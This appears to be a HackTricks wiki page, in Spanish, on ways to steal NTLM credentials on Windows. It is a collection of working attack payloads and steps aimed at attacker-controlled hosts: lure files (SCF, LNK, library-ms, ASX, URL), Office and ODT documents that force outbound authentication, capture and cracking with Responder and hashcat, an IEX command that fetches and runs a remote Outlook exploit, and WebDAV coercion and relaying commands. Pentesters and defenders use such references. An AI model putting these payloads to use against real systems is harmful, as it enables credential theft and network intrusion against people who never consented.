# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>Lugares para robar credenciales NTLM

{{#include ../../banners/hacktricks-training.md}}

**Consulta todas las excelentes ideas de [https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/), desde descargar un archivo de Microsoft Word en línea hasta obtener filtraciones de NTLM: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md y [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>Recurso compartido SMB con permisos de escritura + señuelos UNC activados por el Explorador (ntlm_theft/SCF/LNK/library-ms/desktop.ini)

Si puedes **escribir en un recurso compartido que los usuarios o las tareas programadas exploran en el Explorador**, coloca archivos cuyos metadatos apunten a tu UNC (p. ej., `\\ATTACKER\share`). Al mostrar la carpeta se activa la **autenticación SMB implícita** y se filtra un **NetNTLMv2** a tu listener.<sup>[[1]](#references)</sup>

1. **Genera señuelos** (incluye SCF/URL/LNK/library-ms/desktop.ini/Office/RTF/etc.)

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **Colócalos en el recurso compartido con permisos de escritura** (en cualquier carpeta que abra la víctima):

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **Escucha y descifra**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windows puede acceder a varios archivos a la vez; no se necesitan clics para nada que el Explorador previsualice (`BROWSE TO FOLDER`).

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Listas de reproducción de Windows Media Player (.ASX/.WAX)

Si consigues que un objetivo abra o previsualice una lista de reproducción de Windows Media Player que controlas, puedes filtrar Net‑NTLMv2 apuntando la entrada a una ruta UNC. WMP intentará obtener el contenido multimedia indicado a través de SMB y se autenticará implícitamente.<sup>[[3]](#references)[[4]](#references)</sup>

Ejemplo de carga útil:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

Flujo de recopilación y descifrado:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>Filtración de NTLM mediante un .library-ms incrustado en ZIP (CVE-2025-24071/24055)

El Explorador de Windows gestiona de forma insegura los archivos .library-ms cuando se abren directamente desde un archivo ZIP. Si la definición de la biblioteca apunta a una ruta UNC remota (p. ej., \\attacker\share), basta con explorar o abrir el archivo .library-ms dentro del ZIP para que el Explorador enumere la ruta UNC y envíe la autenticación NTLM al atacante. Esto genera un NetNTLMv2 que se puede descifrar sin conexión o potencialmente retransmitir.<sup>[[2]](#references)</sup>

Archivo .library-ms mínimo que apunta a una ruta UNC del atacante

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

Pasos operativos
- Crea el archivo .library-ms con el XML anterior (configura tu IP o nombre de host).
- Comprímelo en un ZIP (en Windows: Enviar a → Carpeta comprimida [en zip]) y entrega el ZIP al objetivo.
- Ejecuta un listener de captura NTLM y espera a que la víctima abra el archivo .library-ms desde dentro del ZIP.


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Ruta del sonido de recordatorio del calendario de Outlook (CVE-2023-23397): filtración de Net‑NTLMv2 sin clics

Microsoft Outlook para Windows procesaba la propiedad MAPI extendida PidLidReminderFileParameter de los elementos del calendario. Si esa propiedad apuntaba a una ruta UNC (p. ej., \\attacker\share\alert.wav), Outlook se conectaba al recurso compartido SMB cuando se activaba el recordatorio, filtrando el Net‑NTLMv2 del usuario sin necesidad de hacer clic. Esto se corrigió el 14 de marzo de 2023, pero sigue siendo muy relevante para flotas heredadas o sin actualizar y para la respuesta a incidentes históricos.<sup>[[5]](#references)</sup>

Explotación rápida con PowerShell (Outlook COM):

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

Lado del listener:

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

Notas
- La víctima solo necesita tener Outlook para Windows abierto cuando se active el recordatorio.
- La filtración proporciona Net‑NTLMv2, útil para ataques de fuerza bruta sin conexión o para retransmisión (no para pass-the-hash).


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>Filtración de NTLM sin clic mediante iconos de .LNK/.URL (CVE‑2025‑50154: omisión de CVE‑2025‑24054)

El Explorador de Windows muestra automáticamente los iconos de los accesos directos. Investigaciones recientes demostraron que, incluso después del parche de Microsoft de abril de 2025 para los accesos directos con iconos UNC, seguía siendo posible activar la autenticación NTLM sin hacer clic alguno alojando el destino del acceso directo en una ruta UNC y manteniendo el icono local (la omisión del parche recibió el identificador CVE‑2025‑50154). Basta con ver la carpeta para que el Explorador recupere metadatos del destino remoto y envíe NTLM al servidor SMB del atacante.<sup>[[6]](#references)</sup>

Carga útil mínima de acceso directo a Internet (.url):

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

Carga útil de acceso directo a un programa (.lnk) mediante PowerShell:

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

Ideas para la distribución
- Incluye el acceso directo en un ZIP y consigue que la víctima lo explore.
- Coloca el acceso directo en un recurso compartido con permisos de escritura que la víctima vaya a abrir.
- Combínalo con otros archivos señuelo en la misma carpeta para que el Explorador muestre vistas previas de los elementos.

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>Filtración de NTLM sin clic mediante la ruta de icono ExtraData de .LNK (CVE‑2026‑25185)

Windows carga los metadatos de `.lnk` durante la **visualización/vista previa** (al mostrar el icono), no solo al ejecutarlo. CVE‑2026‑25185 muestra una ruta de análisis en la que los bloques **ExtraData** hacen que el shell resuelva una ruta de icono y acceda al sistema de archivos **durante la carga**, enviando NTLM saliente cuando la ruta es remota.

Condiciones clave para activar el comportamiento (observadas en `CShellLink::_LoadFromStream`):
- Incluye **DARWIN_PROPS** (`0xa0000006`) en ExtraData (condición para la rutina de actualización del icono).
- Incluye **ICON_ENVIRONMENT_PROPS** (`0xa0000007`) con **TargetUnicode** definido.
- El cargador expande las variables de entorno en `TargetUnicode` y llama a `PathFileExistsW` en la ruta resultante.

Si `TargetUnicode` se resuelve en una ruta UNC (p. ej., `\\attacker\share\icon.ico`), **basta con ver una carpeta** que contenga el acceso directo para que se produzca una autenticación saliente. La misma ruta de carga también puede activarse mediante la **indexación** y el **análisis antivirus**, lo que la convierte en una superficie práctica de filtración sin clic.<sup>[[7]](#references)</sup>

Las herramientas de investigación (analizador/generador/interfaz de usuario) están disponibles en el proyecto **LnkMeMaybe** para crear e inspeccionar estas estructuras sin usar la interfaz gráfica de Windows.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>Coacción de autenticación de WebDAV / validación de credenciales mediante `davclnt.dll,DavSetCookie`

Se puede abusar del **cliente WebDAV** nativo para forzar a la sesión de inicio de sesión actual a autenticarse en cualquier punto de conexión **HTTP/WebDAV** :

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

Por qué es útil:
- Contra un **servidor WebDAV controlado por el atacante**, puede activar **NTLM sobre HTTP** sin implementar un cliente personalizado.
- Contra **hosts internos**, es una forma discreta de **validar dónde se aceptan las credenciales robadas** antes de moverse lateralmente.<sup>[[9]](#references)</sup>
- El comando es una buena alternativa cuando se filtra **el tráfico SMB saliente** , pero **HTTP/WebDAV** sigue siendo accesible.

Notas operativas:
- El servicio **WebClient** debe estar ejecutándose en el host de origen.
- `rundll32.exe` carga `davclnt.dll` y hace que Windows gestione la autenticación de WebDAV mediante las **credenciales del usuario actual**.<sup>[[10]](#references)</sup>
- Si lo diriges a una infraestructura que controlas, usa un receptor o relé HTTP compatible con NTLM, como:

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

Desde la perspectiva de la detección, las ejecuciones repetidas de `rundll32.exe davclnt.dll,DavSetCookie` contra muchos sistemas internos son una señal clara de **validación de credenciales / preparación de movimiento lateral similar a una campaña de contraseñas** , no de un comportamiento normal de los usuarios.<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>URI de notificación remotas para coaccionar NTLM mediante WebDAV

Si una aplicación resuelve direcciones de ventanas emergentes o vistas web configuradas de forma remota, una dirección `file://` puede coaccionar la autenticación saliente **sin abrir un documento ni usar una carga ejecutable**. En el caso de AOMEI, una notificación de un píxel apuntaba a una ruta WebDAV remota `DavWWWRoot`. Windows intentó la autenticación integrada en esa dirección, exponiendo una respuesta a un desafío NetNTLMv2. El desencadenante fue la resolución de la URI, no la visibilidad de la ventana emergente; sigue dependiendo del controlador de URI de la aplicación, [el comportamiento de Windows WebClient](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution), y de la política de autenticación saliente.<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

A diferencia de la coacción mediante comandos descrita anteriormente, este punto de entrada requiere controlar la [configuración de las notificaciones del software](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger). La ventana de un píxel y la prioridad alta demuestran que una notificación discreta puede hacer que el cliente resuelva la URI.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>Inyección de plantillas remotas de Office (.docx/.dotm) para coaccionar NTLM

Los documentos de Office pueden hacer referencia a una plantilla externa. Si configuras la plantilla adjunta con una ruta UNC, al abrir el documento se autenticará mediante SMB.

Cambios mínimos en las relaciones del DOCX (dentro de word/):

1) Edita word/settings.xml y añade la referencia a la plantilla adjunta:

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) Edita word/_rels/settings.xml.rels y apunta rId1337 a tu UNC:

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) Vuelve a empaquetarlo como .docx y entrégalo. Ejecuta tu listener de captura SMB y espera a que lo abran.

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>Objeto externo ODT para autenticación SMB

Cuando una ruta de carga de documentos acepta `.odt`, pero el objetivo no abre archivos Office `.docx`, usa un objeto externo de OpenDocument en lugar de una plantilla de Office. `auxiliary/fileformat/odt_badodt` de Metasploit genera un ODT cuyo `content.xml` contiene una referencia `draw:object` al abrir, como la siguiente. Configura `LHOST` con el listener SMB, carga el ODT mediante el flujo de trabajo permitido y captura la respuesta NetNTLMv2 saliente cuando un usuario o procesador de documentos lo abra. Una comprobación de la extensión del nombre de archivo no inspecciona esta URL incrustada; las restricciones de NTLM entrante en el objetivo no necesariamente impiden la autenticación saliente.<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

Para ideas posteriores a la captura sobre retransmisión o abuso de NTLM, consulta:

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Referencias
- [1] [HTB: Breach – Recursos compartidos con permisos de escritura como señuelo + captura con Responder → descifrado de NetNTLMv2 → Kerberoast de svc_mssql](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – Filtración de autenticación mediante ZIP .library‑ms (CVE‑2025‑24071/24055) → GenericWrite → AD CS ESC16 para obtener DA (0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — Filtración de NTLM mediante WMP → unión NTFS al webroot para RCE → FullPowers + GodPotato para obtener SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5 vulnerabilidades de NTLM: amenazas de escalada de privilegios sin parchear en Microsoft](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft mitiga la elevación de privilegios en Outlook (CVE‑2023‑23397) y explica la filtración de NTLM mediante PidLidReminderFileParameter](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – Cero clics, un NTLM: elusión del parche de seguridad de Microsoft (CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe: análisis de CVE‑2026‑25185](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [Herramientas LnkMeMaybe de TrustedSec](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – Cuando llama el soporte de TI: análisis de una campaña de ModeloRAT, desde Teams hasta el compromiso del dominio](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – encabezado davclnt.h](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Solicitud WebDAV de Windows Rundll32](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - Lugares de interés para robar hashes NetNTLM](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — Captura de NTLM mediante objeto externo ODT](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group y Mandiant – Investigación de la manipulación efímera de la cadena de suministro](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
